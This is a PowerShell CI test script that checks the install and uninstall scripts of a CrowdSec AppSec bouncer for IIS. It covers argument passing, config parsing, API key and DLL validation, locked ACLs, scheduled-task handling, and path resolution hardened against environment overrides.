# Non-admin checks of scripts\*.ps1, for CI and local use (run under pwsh and Windows PowerShell 5.1):
#  1. every script parses;
#  2. each Invoke-AppCmd call in install.ps1 reaches appcmd as exactly the intended tokens
#     (regression check for PowerShell splitting '-section:x' into two arguments).
# Needs python on PATH as a stand-in for appcmd.exe that prints the argv it receives.
#  3. with -Lint: PSScriptAnalyzer over scripts\ and tests\; Error findings fail, warnings are listed.
#  4. install.ps1's log_only edit for -Enforce, its PE check of the source DLLs (python3*.dll as sample),
#     its API key check, config parsing, the config created with its locked ACL, the retried config write,
#     and the refusal of a different -ApiKeyFile/-AppsecUrl on a kept config.
#  5. iisreset exit codes are checked, /stop runs only when IIS was running and only the services that ran
#     are started again; install.ps1 commits only after its scheduled task is registered; uninstall.ps1's
#     appcmd calls are in a try and its cleanup skips links; the folder ACL does not pass IIS_IUSRS read on
#     to other bouncers' files and is replaced only on a folder install.ps1 created; both scripts refuse a
#     32-bit host; uninstall.ps1 keeps the DLLs while the module is still registered.
#  6. install.ps1 tests the key against a stand-in AppSec (401), rolls back in finally (Ctrl+C), refuses non-AMD64
#     Windows, a differing .bak and a kept config without a usable api_key; uninstall.ps1 deletes in the config
#     folder only when it and its parent are real admin-owned folders, and with -RemoveConfig keeps the config
#     while the module is registered and deletes it only if it is a regular file.
#  7. install.ps1 pipes no config text or key into a cmdlet (Module Logging), rechecks the config folder's parent
#     after creating it, and both scripts take ProgramData from HKLM ProfileList (as the module) and Windows from
#     the system folder, not from the environment; Get-ConfigValue folds ASCII case only.
#  8. both scripts refuse IIS Shared Configuration before any appcmd call; install.ps1 keeps a larger Event Log MaxSize on a re-run.
#  9. install.ps1's config checks (-ValidateConfig and a kept config), its config template, the plain-http refusal, exit codes,
#     -NoHubTask, the kept previous DLLs, the other-bouncers warning; the hub script, run against stand-ins.
# 10. The release checks of README and docs/installation.md run as written, with a stand-in gh.
# 11. CrowdSec's folder is locked before it is scanned and before cscli runs, in all three scripts; who listens on the AppSec port is looked at
#     before anything changes and before the key is sent; the registry copy of the config; appsec_routines; the WebSocket warning.
# 12. The port guard: when it is made, its rollback, the native calls of both scripts, and its removal by uninstall.ps1.
param([switch]$Lint)
$ErrorActionPreference = 'Stop'
$root = Split-Path $PSScriptRoot
$fail = 0

if ($Lint) {
    # Pinned: another installed version would report different findings.
    if (-not (Get-Module -ListAvailable PSScriptAnalyzer | Where-Object Version -EQ '1.25.0')) {
        Install-Module PSScriptAnalyzer -RequiredVersion 1.25.0 -Scope CurrentUser -Force -Repository PSGallery
    }
    Import-Module PSScriptAnalyzer -RequiredVersion 1.25.0 -Force
    $findings = foreach ($d in 'scripts', 'tests') { Invoke-ScriptAnalyzer -Path (Join-Path $root $d) -Recurse }
    foreach ($f in $findings) { '{0,-11} {1}:{2} {3}: {4}' -f $f.Severity, $f.ScriptName, $f.Line, $f.RuleName, $f.Message }
    $errs = @($findings | Where-Object Severity -EQ 'Error')
    if ($errs) { $fail += $errs.Count } else { "ok   PSScriptAnalyzer: no errors ($(@($findings).Count) warning/info findings listed above)" }
}

foreach ($f in Get-ChildItem (Join-Path $root 'scripts') -Filter *.ps1) {
    $errs = $null
    [System.Management.Automation.Language.Parser]::ParseFile($f.FullName, [ref]$null, [ref]$errs) | Out-Null
    if ($errs) { $fail++; "FAIL parse $($f.Name): $($errs[0].Message) (line $($errs[0].Extent.StartLineNumber))" }
    else { "ok   parse $($f.Name)" }
}

$ast = [System.Management.Automation.Language.Parser]::ParseFile((Join-Path $root 'scripts\install.ps1'), [ref]$null, [ref]$null)
$fn = $ast.Find({ param($n) $n -is [System.Management.Automation.Language.FunctionDefinitionAst] -and $n.Name -eq 'Invoke-AppCmd' }, $true)
$calls = $ast.FindAll({ param($n) $n -is [System.Management.Automation.Language.CommandAst] -and $n.GetCommandName() -eq 'Invoke-AppCmd' }, $true)
if (-not $fn -or -not $calls) { $fail++; 'FAIL argv: Invoke-AppCmd or its calls not found in install.ps1' }
else {
    . ([scriptblock]::Create($fn.Extent.Text))
    $AppCmd = (Get-Command python -CommandType Application -ErrorAction Stop | Select-Object -First 1).Source
    $argvPy = Join-Path ([IO.Path]::GetTempPath()) "argv-print-$([guid]::NewGuid()).py"
    Set-Content -Encoding ASCII $argvPy 'import sys, json; print(json.dumps(sys.argv[1:])); sys.exit(1)'
    $Name = 'CrowdSecAppSecBouncer'
    $Backup = 'crowdsec-iis-bouncer-0000'
    foreach ($c in $calls) {
        # Same call, with the printer script inserted as python's first argument.
        $text = $c.Extent.Text -replace '^Invoke-AppCmd', "Invoke-AppCmd '$argvPy'"
        $argv = $null
        try { Invoke-Expression $text } catch {
            # Invoke-AppCmd throws "... failed (1): <output>"; the output is the JSON argv list.
            if ($_.Exception.Message -match '(\["[^\r\n]*\])') { $argv = @($Matches[1] | ConvertFrom-Json | ForEach-Object { $_ }) }  # 5.1 emits the array as one object
        }
        $ok = $argv -and $argv.Count -eq 5 -and $argv[0] -eq 'set' -and $argv[1] -eq 'config' -and
              $argv[2] -like '/section:system.webServer/*' -and $argv[3] -like '/+`[*`]' -and $argv[4] -eq '/commit:apphost'
        if (-not $ok) { $ok = $argv -and $argv.Count -eq 3 -and $argv[0] -in 'add', 'restore', 'delete' -and $argv[1] -eq 'backup' -and $argv[2] -eq $Backup }
        if ($ok) { "ok   argv $($argv -join ' ')" }
        else { $fail++; "FAIL argv for: $($c.Extent.Text)`n     got: $($argv -join ' | ')" }
    }
    Remove-Item $argvPy -ErrorAction SilentlyContinue
}

# 4. install.ps1's ConvertTo-LogOnlyFalse (-Enforce on a kept config) and Assert-PeDll (source DLL check).
$fns = @{}
foreach ($n in 'ConvertTo-LogOnlyFalse', 'Assert-PeDll', 'Assert-ApiKey', 'Get-LockedAcl', 'New-LockedFile', 'Write-ConfigFile', 'Get-ConfigValue', 'Get-AppsecStatus', 'Test-SharedConfig',
    'ConvertTo-AsciiLower', 'Test-Cidr', 'Test-ConfigSetting', 'Get-ConfigProblem', 'Get-KeptConfigText', 'Test-LoopbackUrl', 'Save-PreviousDll', 'Get-OtherBouncer', 'New-LockedDirectory', 'Open-FolderAnchor', 'Get-UntrustedItem',
    'Lock-CrowdsecFolder', 'Get-CrowdsecSetting', 'Get-LocalAddress', 'Get-AppsecListener', 'Get-AppsecRoutine', 'Get-CopySecurity', 'Get-ConfigCopy', 'Set-ConfigCopy', 'Get-WebSocketSite', 'Get-GuardProgram', 'Add-NativeType', 'Test-GuardDll', 'Get-PortGuard', 'Set-PortGuard') {
    $fns[$n] = $ast.Find({ param($x) $x -is [System.Management.Automation.Language.FunctionDefinitionAst] -and $x.Name -eq $n }.GetNewClosure(), $true)
    if ($fns[$n]) { . ([scriptblock]::Create($fns[$n].Extent.Text)) } else { $fail++; "FAIL $n not found in install.ps1" }
}
if ($fns['ConvertTo-LogOnlyFalse']) {
    $ConfigPath = 'test.yaml'
    $cases = @(
        @("a: 1`r`nlog_only: true`r`nb: 2`r`n", "a: 1`r`nlog_only: false`r`nb: 2`r`n"),
        @("a: 1`r`n  LOG_ONLY : yes`r`n", "a: 1`r`nlog_only: false`r`n"),
        @("a: 1`r`n# log_only: true`r`n", "a: 1`r`n# log_only: true`r`nlog_only: false`r`n"),
        @("a: 1`r`n`r`n", "a: 1`r`nlog_only: false`r`n"),
        @("api_key: k`rlog_only: true`r`n", "api_key: k`rlog_only: false`r`n"))  # a lone CR ends a line in ParseConfig
    foreach ($c in $cases) {
        $got = ConvertTo-LogOnlyFalse $c[0]
        if ($got -ceq $c[1]) { "ok   log_only $($c[0] -replace '\r\n', '\n')" } else { $fail++; "FAIL log_only $($c[0] -replace '\r\n', '\n') got: $($got -replace '\r\n', '\n')" }
    }
    $threw = $false
    try { ConvertTo-LogOnlyFalse "log_only: true`r`nlog_only: true`r`n" | Out-Null } catch { $threw = $true }
    if ($threw) { 'ok   log_only: two lines rejected' } else { $fail++; 'FAIL log_only: two lines accepted' }
}
if ($fns['Assert-PeDll']) {
    # python's own DLL stands in for a built module: an x64 DLL on CI and dev machines.
    $dll = Get-ChildItem (Split-Path $AppCmd) -Filter 'python3*.dll' | Select-Object -First 1
    $expect = @(
        @($dll.FullName, 0x8664, $true), @($dll.FullName, 0x14C, $false),
        @($AppCmd, 0x8664, $false), @((Join-Path $root 'scripts\install.ps1'), 0x8664, $false))
    foreach ($e in $expect) {
        $ok = $true
        try { $null = Assert-PeDll $e[0] $e[1] } catch { $ok = $false }
        if ($ok -eq $e[2]) { "ok   Assert-PeDll $(Split-Path -Leaf $e[0]) 0x$('{0:X}' -f $e[1]) -> $($e[2])" }
        else { $fail++; "FAIL Assert-PeDll $($e[0]) 0x$('{0:X}' -f $e[1]): expected $($e[2])" }
    }
    # The checked bytes are what gets installed: a source swapped after the check must not reach System32\inetsrv.
    $got = Assert-PeDll $dll.FullName 0x8664
    if ($got -is [byte[]] -and $got.Length -eq $dll.Length) { 'ok   Assert-PeDll returns the bytes it checked' } else { $fail++; 'FAIL Assert-PeDll must return the checked bytes as one byte[]' }
}
if ($fns['Test-SharedConfig']) {
    # IIS Shared Configuration (redirection.config enabled) puts the registration in a farm-wide file: install must refuse.
    $rc = Join-Path ([IO.Path]::GetTempPath()) "redir-$([guid]::NewGuid()).xml"
    $got = foreach ($x in '<configuration><configurationRedirection enabled="true" path="\\s\c" /></configuration>',
                          '<configuration><configurationRedirection enabled="True" /></configuration>',
                          '<configuration><configurationRedirection /></configuration>', '<configuration />', $null) {
        if ($null -eq $x) { Remove-Item -LiteralPath $rc -Force } else { [IO.File]::WriteAllText($rc, $x) }
        [bool](Test-SharedConfig $rc)
    }
    if (($got -join ',') -eq 'True,True,False,False,False') { 'ok   Test-SharedConfig detects an enabled redirection.config' } else { $fail++; "FAIL Test-SharedConfig got: $($got -join ',')" }
}
$maxIf = $ast.Find({ param($n) $n -is [System.Management.Automation.Language.IfStatementAst] -and $n.Clauses[0].Item2.Extent.Text -match '-Name MaxSize' }, $true)
$maxGet = $ast.Find({ param($n) $n -is [System.Management.Automation.Language.AssignmentStatementAst] -and $n.Extent.Text -match '^\$maxSize = ' }, $true)
if (-not $maxIf -or -not $maxGet) { $fail++; 'FAIL install.ps1: MaxSize must be set only through an if after $maxSize = ...' }
else {
    # A re-run keeps an admin's larger Event Log size (HKCU stands in for the log key: no admin rights needed).
    $logKey = "HKCU:\Software\cs-iis-bouncer-test-$([guid]::NewGuid())"
    $got = foreach ($v in $null, 1048576, 209715200, -1) {
        New-Item -Force $logKey | Out-Null
        if ($null -ne $v) { New-ItemProperty -Force $logKey -Name MaxSize -PropertyType DWord -Value $v | Out-Null }
        . ([scriptblock]::Create($maxGet.Extent.Text)); . ([scriptblock]::Create($maxIf.Extent.Text))
        (Get-ItemProperty $logKey).MaxSize
        Remove-Item -LiteralPath $logKey -Force
    }
    # 0xFFFFFFFF reads as UInt32 or Int32 depending on the host.
    if (($got -join ',') -match '^20971520,20971520,209715200,(-1|4294967295)$') { 'ok   install.ps1 sets the Event Log MaxSize to 20 MB only when missing or smaller' }
    else { $fail++; "FAIL install.ps1 MaxSize after re-run: $($got -join ',')" }
}
if ($fns['Assert-ApiKey']) {
    foreach ($e in @(@('abcDEF09+/=_-', $true), @('', $false), @('a b', $false), @("a`nb", $false), @('a#b', $false), @("ab`n", $false),
                       @("abc$([char]0x212A)", $false), @("abc$([char]0x130)", $false))) {  # non-ASCII letters that fold to k / i
        $ok = $true
        try { Assert-ApiKey $e[0] 'test' } catch { $ok = $false }
        if ($ok -eq $e[1]) { "ok   Assert-ApiKey '$($e[0] -replace '\n', '\n')' -> $($e[1])" } else { $fail++; "FAIL Assert-ApiKey '$($e[0] -replace '\n', '\n')': expected $($e[1])" }
    }
}
if ($fns['Get-ConfigValue']) {
    # As logic.cpp's ParseConfig: comments, both quote styles, bad quoting skipped, lone CR ends a line.
    $t = "a: 1`r`n  API_KEY : k1 # c`r`n# api_key: no`r`napi_key: 'k''2'  # c`rapi_key: `"k\`"3`"`napi_key: 'bad`napi_key: a#b"
    $got = @(Get-ConfigValue $t 'api_key')
    if (($got -join '|') -ceq "k1|k'2|k`"3|a#b") { 'ok   Get-ConfigValue parses as the module' } else { $fail++; "FAIL Get-ConfigValue got: $($got -join '|')" }
    # A kept config whose last api_key is blank (the module then passes everything) must be refused.
    $got = @(Get-ConfigValue "api_key: k1`r`napi_key:`r`n" 'api_key')
    $ok = $true
    try { Assert-ApiKey $got[-1] 'test' } catch { $ok = $false }
    if ($got.Count -eq 2 -and -not $ok) { 'ok   a trailing blank api_key line fails Assert-ApiKey' } else { $fail++; "FAIL trailing blank api_key accepted: $($got -join '|')" }
    # ParseConfig folds A-Z only: a key spelled with U+212A (Kelvin) or U+017F (long s) is unknown to the module.
    $got = @(Get-ConfigValue "api_$([char]0x212A)ey: k1" 'api_key') + @(Get-ConfigValue "app$([char]0x17F)ec_url: http://x/" 'appsec_url') + @(Get-ConfigValue 'Api_Key: k2' 'api_key')
    if (($got -join '|') -ceq 'k2') { 'ok   Get-ConfigValue folds ASCII case only' } else { $fail++; "FAIL Get-ConfigValue non-ASCII key names: $($got -join '|')" }
    # ParseConfig strips one BOM: install.ps1 must strip exactly one too (an ordinal check, also on PS 5.1) and refuse a second.
    $bomAst = @($ast.FindAll({ param($x) $x -is [System.Management.Automation.Language.StatementAst] -and $x.Extent.Text -match '^(\$prevText = \[Text\.Encoding\]|if \(\$prev(Text|Config)\.Length)' }, $true))
    # Line 1 is a comment the BOM bytes garble; api_key on line 2 is still found by the module, so without the guards each case gives 'k1'.
    # A UTF-16 BOM over ASCII lines: a BOM-sniffing rewrite would turn the file into garbage.
    $bomCases = @(
        @{ Name = 'no-BOM'; Bom = @(); Want = 'k1' },
        @{ Name = 'single-BOM'; Bom = @(0xEF, 0xBB, 0xBF); Want = 'k1' },
        @{ Name = 'double-BOM'; Bom = @(0xEF, 0xBB, 0xBF, 0xEF, 0xBB, 0xBF); Want = 'refused' },
        @{ Name = 'UTF-16LE-BOM'; Bom = @(0xFF, 0xFE); Want = 'refused' },
        @{ Name = 'UTF-16BE-BOM'; Bom = @(0xFE, 0xFF); Want = 'refused' }
    )
    foreach ($c in $bomCases) {
        $prevConfig = [byte[]]($c.Bom + [Text.Encoding]::ASCII.GetBytes("# comment`r`napi_key: k1`r`n"))
        $got = try { foreach ($b in $bomAst) { . ([scriptblock]::Create($b.Extent.Text)) }; @(Get-ConfigValue $prevText 'api_key') -join '|' } catch { 'refused' }
        # The -Enforce rewrite starts from $prevText: it must keep the key the module reads.
        if ($got -ceq 'k1' -and (@(Get-ConfigValue (ConvertTo-LogOnlyFalse $prevText) 'api_key') -join '|') -cne 'k1') { $got = 'rewrite lost api_key' }
        if ($bomAst.Count -eq 4 -and $got -ceq $c.Want) { "ok   a $($c.Name) kept config gives '$($c.Want)'" } else { $fail++; "FAIL $($c.Name) config: got '$got' (want '$($c.Want)', $($bomAst.Count) statements)" }
    }
}
if ($fns['Get-AppsecStatus']) {
    # A stand-in AppSec that answers 401 (key rejected) and hands back the request it got.
    $l = New-Object Net.Sockets.TcpListener ([Net.IPAddress]::Loopback, 0)
    $l.Start()
    $port = $l.LocalEndpoint.Port
    $ps = [powershell]::Create().AddScript({
        param($l)
        $c = $l.AcceptTcpClient(); $s = $c.GetStream(); $buf = New-Object byte[] 8192; $req = ''
        while ($req -notmatch "`r`n`r`n") { $n = $s.Read($buf, 0, $buf.Length); if ($n -le 0) { break }; $req += [Text.Encoding]::ASCII.GetString($buf, 0, $n) }
        $r = [Text.Encoding]::ASCII.GetBytes("HTTP/1.1 401 Unauthorized`r`nContent-Length: 0`r`nConnection: close`r`n`r`n")
        $s.Write($r, 0, $r.Length); $c.Close(); $req
    }).AddArgument($l)
    $job = $ps.BeginInvoke()
    $code = Get-AppsecStatus "http://127.0.0.1:$port/" 'k3y'
    $req = $ps.EndInvoke($job) | Out-String
    $ps.Dispose(); $l.Stop()
    if ($code -eq 401 -and $req -match '(?m)^X-Crowdsec-Appsec-Api-Key: k3y\r?$' -and $req -match '(?m)^X-Crowdsec-Appsec-Ip: ') { 'ok   Get-AppsecStatus sends the key and reports 401' }
    else { $fail++; "FAIL Get-AppsecStatus got $code for: $req" }
    $code = Get-AppsecStatus "http://127.0.0.1:$port/" 'k3y'  # listener stopped: nothing answers
    if ($code -eq 0) { 'ok   Get-AppsecStatus reports 0 when nothing answers' } else { $fail++; "FAIL Get-AppsecStatus on a closed port: $code" }
}
if ($fns['New-LockedFile']) {
    $tmp = [IO.Path]::GetTempFileName()
    $threw = $false
    try { New-LockedFile $tmp ([byte[]](65, 66)) } catch { $threw = $true }
    if ($threw -and (Get-Item $tmp).Length -eq 0) { 'ok   New-LockedFile refuses an existing file' } else { $fail++; 'FAIL New-LockedFile wrote into an existing file' }
    Remove-Item $tmp
    # Setting the Administrators owner needs an elevated token (CI runners are).
    if (([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)) {
        New-LockedFile $tmp ([byte[]](65, 66))
        $a = Get-Acl -LiteralPath $tmp
        $ids = @($a.Access | ForEach-Object { $_.IdentityReference.Translate([Security.Principal.SecurityIdentifier]).Value } | Sort-Object)
        if ([IO.File]::ReadAllText($tmp) -ceq 'AB' -and $a.AreAccessRulesProtected -and ($ids -join ',') -eq 'S-1-5-18,S-1-5-32-544,S-1-5-32-568' -and
            $a.GetOwner([Security.Principal.SecurityIdentifier]).Value -eq 'S-1-5-32-544') { 'ok   New-LockedFile creates the file with the locked ACL' }
        else { $fail++; "FAIL New-LockedFile ACL: owner $($a.Owner), rules $($ids -join ',')" }
        Remove-Item $tmp
    } elseif ($env:GITHUB_ACTIONS) { $fail++; 'FAIL New-LockedFile ACL check skipped: the CI runner is not elevated' }
    else { 'skip New-LockedFile ACL check (not elevated)' }
}
if ($fns['Write-ConfigFile']) {
    # A reader like w3wp (sharing read only) for 0.7 s: the write is retried until it is gone.
    $tmp = [IO.Path]::GetTempFileName()
    $ps = [powershell]::Create().AddScript({ param($p) $h = [IO.File]::Open($p, 'Open', 'Read', 'Read'); Start-Sleep -Milliseconds 700; $h.Dispose() }).AddArgument($tmp)
    $job = $ps.BeginInvoke()
    Start-Sleep -Milliseconds 200
    Write-ConfigFile $tmp ([byte[]](65, 66))
    $ps.EndInvoke($job) | Out-Null
    $ps.Dispose()
    if ([IO.File]::ReadAllText($tmp) -ceq 'AB') { 'ok   Write-ConfigFile retries a sharing violation' } else { $fail++; 'FAIL Write-ConfigFile did not write' }
    Remove-Item $tmp
    $threw = $false
    try { Write-ConfigFile (Join-Path $root 'no-such-dir\x') ([byte[]](65)) } catch { $threw = $true }
    if ($threw) { 'ok   Write-ConfigFile rethrows other errors' } else { $fail++; 'FAIL Write-ConfigFile swallowed an error' }
}
$iText = Get-Content -Raw (Join-Path $root 'scripts\install.ps1')
if ($iText -match '\[IO\.File\]::WriteAll\w+\(\$ConfigPath' -or $iText -match 'New-Item[^\r\n]*\$ConfigPath\b') { $fail++; 'FAIL install.ps1 must create the config with New-LockedFile and write it with Write-ConfigFile' }
else { 'ok   install.ps1 creates the config only with New-LockedFile' }
# Module Logging (event 4103) records what a cmdlet pipeline receives: none may carry config text or the key.
$leaks = @($ast.FindAll({ param($n) $n -is [System.Management.Automation.Language.PipelineAst] -and $n.PipelineElements.Count -gt 1 -and
    $n.PipelineElements[0].Extent.Text -match '\$ConfigPath\)|\$(key|fileKey|cfgKey|prevText|prevConfig|text)\b' }, $true) | ForEach-Object { $_.Extent.Text })
if (-not $leaks) { 'ok   install.ps1 pipes no config text or key into a cmdlet' } else { $fail++; "FAIL install.ps1 pipes config text or the key (Module Logging records it): $($leaks -join ' ;; ')" }
# The parent of the bouncers folder may have been created by a user after the first owner check: checked again after New-Item.
$ni = $iText.IndexOf("`nNew-LockedDirectory `$ConfigDir")
$po = $iText.LastIndexOf("Assert-TrustedOwner (Split-Path `$ConfigDir) 'folder'")
if ($ni -ge 0 -and $po -gt $ni -and $iText.LastIndexOf('Assert-NoLink (Split-Path $ConfigDir)') -gt $ni) { 'ok   install.ps1 checks the config folder''s parent again after creating it' }
else { $fail++; 'FAIL install.ps1 must check the owner and links of the config folder''s parent after New-LockedDirectory' }
# Both scripts find ProgramData, Program Files and Windows as the module and IIS do, not from a changeable environment
# (an elevated admin's HKCU\Environment overrides ProgramFiles: the SYSTEM hub task would run a script from where it points).
$savedPd = $env:ProgramData; $savedPf = $env:ProgramFiles
foreach ($s in 'install.ps1', 'uninstall.ps1') {
    $sAst = [System.Management.Automation.Language.Parser]::ParseFile((Join-Path $root "scripts\$s"), [ref]$null, [ref]$null)
    $defs = @($sAst.EndBlock.Statements | Where-Object { $_ -is [System.Management.Automation.Language.AssignmentStatementAst] -and $_.Left.Extent.Text -in '$WinDir', '$ProgramData', '$ProgramFiles' })
    $env:ProgramData = $env:ProgramFiles = 'Z:\elsewhere'
    $WinDir = $ProgramData = $ProgramFiles = $null
    try { foreach ($d in $defs) { . ([scriptblock]::Create($d.Extent.Text)) } } finally { $env:ProgramData = $savedPd; $env:ProgramFiles = $savedPf }
    $sText = $sAst.Extent.Text
    if ($defs.Count -eq 3 -and $ProgramData -match '^[A-Za-z]:\\' -and $ProgramData -ne 'Z:\elsewhere' -and $ProgramFiles -match '^[A-Za-z]:\\' -and $ProgramFiles -ne 'Z:\elsewhere' -and
        $WinDir -eq (Split-Path ([Environment]::SystemDirectory)) -and $sText -notmatch '(?i)env:\\?\{?Program|\$\{env:|GetEnvironmentVariable|ProgramW6432' -and $sText -notmatch 'Join-Path \$env:windir' -and
        $sText -match "\`$ConfigDir  = Join-Path \`$ProgramData " -and $sText -match "\`$InstallDir = Join-Path \`$ProgramFiles " -and $sText -match "\`$Cscli      = Join-Path \`$ProgramFiles ") { "ok   $s takes ProgramData ($ProgramData) and Program Files ($ProgramFiles) from HKLM, not the environment" }
    else { $fail++; "FAIL $s must build its paths from HKLM ProgramData, ProgramFilesDir and the system Windows folder (got '$ProgramData', '$ProgramFiles', '$WinDir', $($defs.Count) defs)" }
    $multi = @('$InstallDir', '$Cscli', '$ConfigDir', '$ConfigPath', '$hubScript' | Where-Object { $v = $_
        @($sAst.FindAll({ param($n) $n -is [System.Management.Automation.Language.AssignmentStatementAst] -and $n.Left.Extent.Text -eq $v }.GetNewClosure(), $true)).Count -gt 1 })
    if (-not $multi) { "ok   $s assigns its install paths once" } else { $fail++; "FAIL $s assigns $($multi -join ', ') more than once" }
    # `Join-Path $WinDir"x"` parses as one argument, so Join-Path prompts for ChildPath: every call needs Path and ChildPath.
    $badJoins = @($sAst.FindAll({ param($n) $n -is [System.Management.Automation.Language.CommandAst] -and $n.GetCommandName() -eq 'Join-Path' }, $true) |
        Where-Object { @($_.CommandElements | Select-Object -Skip 1 | Where-Object { $_ -isnot [System.Management.Automation.Language.CommandParameterAst] }).Count -ne 2 } |
        ForEach-Object { $_.Extent.Text })
    if (-not $badJoins) { "ok   $s passes Path and ChildPath to every Join-Path" } else { $fail++; "FAIL $s has Join-Path calls without exactly 2 arguments: $($badJoins -join ' ;; ')" }
}
Remove-Variable WinDir, ProgramData, ProgramFiles -ErrorAction SilentlyContinue
# Each CrowdSec restart by the hub task leaves AppSec unreachable for ~20 s (passthrough: requests pass uninspected). A fixed
# 03:00 start would make that window predictable; the task also runs powershell.exe by full path, not through PATH.
$cmds = @($ast.FindAll({ param($n) $n -is [System.Management.Automation.Language.CommandAst] }, $true))
$trig = @($cmds | Where-Object { $_.GetCommandName() -eq 'New-ScheduledTaskTrigger' })
$act = @($cmds | Where-Object { $_.GetCommandName() -eq 'New-ScheduledTaskAction' })
if ($trig.Count -eq 1 -and $trig[0].Extent.Text -match '-RandomDelay \(New-TimeSpan -Hours [1-9]\)$' -and
    $act.Count -eq 1 -and $act[0].Extent.Text -match "^New-ScheduledTaskAction -Execute \(Join-Path \`$WinDir 'System32\\WindowsPowerShell\\v1\.0\\powershell\.exe'\) ") { 'ok   install.ps1 hub task starts at a random time and runs powershell.exe by full path' }
else { $fail++; 'FAIL install.ps1 hub task needs one trigger with -RandomDelay and one action running the full powershell.exe path' }
# SYSTEM runs the hub script: folder and script get the admin-only ACL. It tests the config before a restart and logs a failed one.
$hubAt = $iText.IndexOf('$hubTouched = $true')
if ($iText.IndexOf('Set-LockedAcl $InstallDir -Directory') -in 0..$hubAt -and $iText.IndexOf('Set-LockedAcl $hubScript -AdminOnly') -gt $hubAt -and
    $iText.IndexOf('Set-LockedAcl $hubScript') -lt $iText.LastIndexOf('Register-ScheduledTask -TaskName') -and
    $iText.IndexOf('& ''$Crowdsec'' -c ''$CrowdsecConfig'' -t *> `$null') -in ($hubAt + 1)..$iText.IndexOf('`$svc.Stop()') -and
    $iText.IndexOf('if (`$LASTEXITCODE -ne 0) { Stop-WithEvent ''crowdsec -t rejects') -in ($hubAt + 1)..$iText.IndexOf('`$svc.Stop()') -and
    -not @($ast.FindAll({ param($n) $n -is [System.Management.Automation.Language.ExpandableStringExpressionAst] -and $n.Value -match '(?m)^\s*(Restart|Stop)-Service' }, $true))) { 'ok   install.ps1 locks the hub script''s ACL and the script tests the config before restarting CrowdSec' }
else { $fail++; 'FAIL install.ps1 must lock the hub folder and script ACL before registering the task, and test the config (crowdsec -t) before stopping CrowdSec (not with Restart-Service, which can hang)' }
# The checked source DLL bytes are installed, never a second read of the source.
if ($iText -notmatch 'Copy-Item[^\r\n]*\$t\.src' -and $iText -match '\$t\.bytes = Assert-PeDll \$t\.src' -and $iText -match '\[IO\.File\]::WriteAllBytes\(\$t\.dst, \$t\.bytes\)') { 'ok   install.ps1 installs the DLL bytes it checked' }
else { $fail++; 'FAIL install.ps1 must install the DLL bytes Assert-PeDll checked, not copy the source again' }
if ($iText -match '\$AppsecUrl -cne \$cfgUrl' -and $iText -match '\$fileKey -ceq \$cfgKey\[-1\]') { 'ok   install.ps1 refuses a different -ApiKeyFile/-AppsecUrl on a kept config' }
else { $fail++; 'FAIL install.ps1 must refuse a different -ApiKeyFile/-AppsecUrl when the config exists' }
# A user may create a task of that name first; -Force would keep their rights on it. Refused before the transaction.
# AST, top level: comments and strings cannot satisfy it. Any error other than not-found (an unreadable task) is refused.
$top = @($ast.EndBlock.Statements)
$getTask = $top | Where-Object { $_ -is [System.Management.Automation.Language.TryStatementAst] -and $_.Body.Extent.Text -eq "{ `$oldTask = Get-ScheduledTask -TaskName `$TaskName -TaskPath '\' -ErrorAction Stop }" -and $_.CatchClauses[0].Body.Extent.Text -match "^\{ if \(\`$_\.CategoryInfo\.Category -ne 'ObjectNotFound'\) \{ throw " }
$ownIf = $top | Where-Object { $_ -is [System.Management.Automation.Language.IfStatementAst] -and $_.Clauses[0].Item1.Extent.Text -eq "`$oldTask -and `$oldTask.Principal.UserId -notin 'SYSTEM', 'NT AUTHORITY\SYSTEM', 'S-1-5-18'" -and $_.Clauses[0].Item2.Extent.Text -match '^\{ throw ' }
$txStart = ($top | Where-Object { $_.Extent.Text -eq '$installed = $false' } | Select-Object -First 1).Extent.StartOffset
if ($getTask -and $ownIf -and $getTask.Extent.StartOffset -lt $ownIf.Extent.StartOffset -and $ownIf.Extent.EndOffset -lt $txStart -and
    @($cmds | Where-Object { $_.GetCommandName() -eq 'Register-ScheduledTask' -and $_.Extent.Text -match '-Force' }).Count -eq 0) { 'ok   install.ps1 refuses an existing hub task that does not run as SYSTEM' }
else { $fail++; 'FAIL install.ps1 must refuse an existing non-SYSTEM hub task and never register over a task (-Force)' }
# An update in place keeps the rights of whoever created the old task: it is removed first, and put back by the rollback if the new one fails.
$regAll = @($cmds | Where-Object { $_.GetCommandName() -eq 'Register-ScheduledTask' })
$swap = $ast.Find({ param($n) $n -is [System.Management.Automation.Language.IfStatementAst] -and $n.Clauses[0].Item1.Extent.Text -eq '$oldTask' -and $n.Extent.Text -match 'Export-ScheduledTask' }, $true)
$back = $ast.Find({ param($n) $n -is [System.Management.Automation.Language.IfStatementAst] -and $n.Clauses[0].Item1.Extent.Text -eq '$oldTaskXml' }, $true)
$got = if ($regAll.Count -eq 2 -and $swap -and $back) {
    $steps = $swap.Extent.Text + "`n" + $regAll[0].Extent.Text + "`n`$oldTaskXml = `$null"
    foreach ($c in @('upgrade', $true, 'none'), @('first install', $false, 'none'), @('register fails', $true, 'new'), @('unregister fails', $true, 'un'), @('put back fails', $true, 'both')) {
        & { $oldTask = $c[1]; $mode = $c[2]; $TaskName = 't'; $oldTaskXml = $null; $failed = @(); $action = $trigger = 1; $script:log = @()
            function Export-ScheduledTask { 'oldxml' }
            function Unregister-ScheduledTask { if ($mode -eq 'un') { throw 'x' }; $script:log += 'un' }
            function Register-ScheduledTask { param($TaskName, $TaskPath, $Action, $Trigger, $User, $RunLevel, $Xml, $ErrorAction) if (($mode -eq 'new' -and -not $Xml) -or $mode -eq 'both') { throw 'x' }; $script:log += "reg$Xml-$User-$ErrorAction" }
            try { . ([scriptblock]::Create($steps)) } catch { $script:log += 'threw' }
            . ([scriptblock]::Create($back.Extent.Text)) 3>$null
            "$($c[0])=$($script:log -join ' ') $($failed.Count)" }
    } }
if (($got -join ';') -eq 'upgrade=un reg-SYSTEM-Stop 0;first install=reg-SYSTEM-Stop 0;register fails=un threw regoldxml-SYSTEM-Stop 0;unregister fails=threw 0;put back fails=un threw 1') { 'ok   install.ps1 replaces its old hub task with a new one and puts it back on rollback' }
else { $fail++; "FAIL install.ps1 hub task swap: $($got -join ';')" }
# Cmdlets of modules not loaded yet are looked up on PATH, then in the module folders: both scripts and the hub script set
# both to Windows' own before any command, and no param default runs a command.
